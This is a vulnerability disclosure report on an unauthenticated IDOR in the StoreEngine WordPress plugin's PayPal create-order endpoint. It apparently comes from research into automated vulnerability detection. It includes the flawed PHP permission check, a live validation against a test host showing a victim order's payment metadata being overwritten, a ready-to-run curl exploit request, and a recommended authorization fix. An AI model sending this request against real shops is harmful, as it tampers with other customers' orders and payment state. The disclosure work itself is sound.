# StoreEngine AUTHZ-2 Submission Report

**Title**: Unauthenticated IDOR in PayPal create-order endpoint allows payment-session pollution of foreign orders  
**Product**: StoreEngine WordPress plugin  
**Date**: 2026-04-18  
**Target**: `http://192.168.115.88:19999/`

## Summary

The PayPal checkout initialization endpoint does not verify that the caller owns the referenced order. An unauthenticated caller can submit an arbitrary `order_id` and cause StoreEngine to create a PayPal checkout order for that foreign order, then persist the returned PayPal order ID onto the victim order as `_paypal_order_id`.

I confirmed this against a live test instance using existing order `3`, which belongs to another customer. The issue is a real broken-access-control flaw with a write-side effect on order payment metadata.

## Affected Endpoint

- `POST /wp-json/storeengine/v1/payment/paypal/create-order`

## Vulnerable Code

The permission callback authorizes based only on whether the supplied order exists:

```php
public function checkout_permissions_check( WP_REST_Request $request ) {
    $order_id = $request->get_param( 'order_id' );
    if ( $order_id ) {
        $order = Helper::get_order( $order_id );
        return $order instanceof Order;
    }

    return false;
}
```

The endpoint then creates a PayPal order and writes the PayPal ID into the target order:

```php
$paypalOrder = PaypalExpressService::init()->create_order( $order );

if ( isset( $paypalOrder->id ) ) {
    $order->add_meta_data( '_paypal_order_id', $paypalOrder->id, true );
    $order->save();
}
```

References:

- [api.php](/home/xinchu/research/expr_llm4vd/LLM-VD-Trace/target_apps/wp_plugins/storeengine/addons/paypal/api.php#L56)
- [api.php](/home/xinchu/research/expr_llm4vd/LLM-VD-Trace/target_apps/wp_plugins/storeengine/addons/paypal/api.php#L106)

## Preconditions

- PayPal sandbox credentials are configured in the plugin
- A valid order exists in the system
- No login session is required

## Live Validation

### Victim Order Before Request

Order `3` existed before testing and belonged to another customer:

```text
id=3
customer_id=4
billing_email=ai_victim@example.com
payment_method=check
_paypal_order_id=77425894E11883812
```

### Unauthenticated Request

```http
POST /wp-json/storeengine/v1/payment/paypal/create-order HTTP/1.1
Host: 192.168.115.88:19999
Content-Type: application/json

{"order_id":3,"payment_method":"paypal"}
```

### Response

The application returned `200 OK` to an unauthenticated request and created a real PayPal sandbox order:

```http
HTTP/1.1 200 OK
Content-Type: application/json; charset=UTF-8

{"id":"1XV92858X84389631","status":"CREATED","links":[{"href":"https:\/\/api.sandbox.paypal.com\/v2\/checkout\/orders\/1XV92858X84389631","rel":"self","method":"GET"},{"href":"https:\/\/www.sandbox.paypal.com\/checkoutnow?token=1XV92858X84389631","rel":"approve","method":"GET"},{"href":"https:\/\/api.sandbox.paypal.com\/v2\/checkout\/orders\/1XV92858X84389631","rel":"update","method":"PATCH"},{"href":"https:\/\/api.sandbox.paypal.com\/v2\/checkout\/orders\/1XV92858X84389631\/capture","rel":"capture","method":"POST"}]}
```

### Server-Side State After Request

After the unauthenticated request, the victim order's `_paypal_order_id` value changed to the newly returned PayPal ID:

```text
order_id=3
_paypal_order_id=1XV92858X84389631
```

This confirms that the request not only passed authorization but also mutated payment-related state on a foreign order.

## Security Impact

Impact should be described conservatively as payment-session pollution of another user's order.

Confirmed impact:

- an unauthenticated attacker can initialize a PayPal checkout session for a foreign order
- the returned PayPal order ID is written onto the victim order as `_paypal_order_id`
- this pollutes the victim order's payment session and can interfere with later checkout handling for that order

I am not claiming direct account takeover or unauthorized fund transfer. The validated issue is that unauthorized users can bind a new PayPal checkout session to someone else's order, causing payment-flow state pollution and loss of order/payment integrity.

## Reproduction Steps

1. Ensure PayPal sandbox is configured in StoreEngine.
2. Identify an existing order ID that belongs to another user, for example `3`.
3. Without logging in, send:

```bash
curl -i -sS -X POST 'http://192.168.115.88:19999/wp-json/storeengine/v1/payment/paypal/create-order' \
  -H 'Content-Type: application/json' \
  --data '{"order_id":3,"payment_method":"paypal"}'
```

4. Observe `HTTP/1.1 200 OK` and a PayPal response containing:
   - `id`
   - `status":"CREATED"`
   - an `approve` link
5. Inspect the target order server-side and confirm `_paypal_order_id` now equals the returned PayPal `id`.

## Root Cause

The endpoint treats order existence as sufficient authorization. It does not verify any of the following before performing a payment-side effect:

- current user owns the order
- caller presents a valid guest order key
- caller has an administrative capability

## Recommended Fix

Before creating a PayPal order, require one of:

- the current authenticated user matches the order's `customer_id`
- a valid guest order key tied to that order
- an administrative capability such as `manage_options`

If authorization fails, return `403` before any PayPal API call or order metadata write occurs.
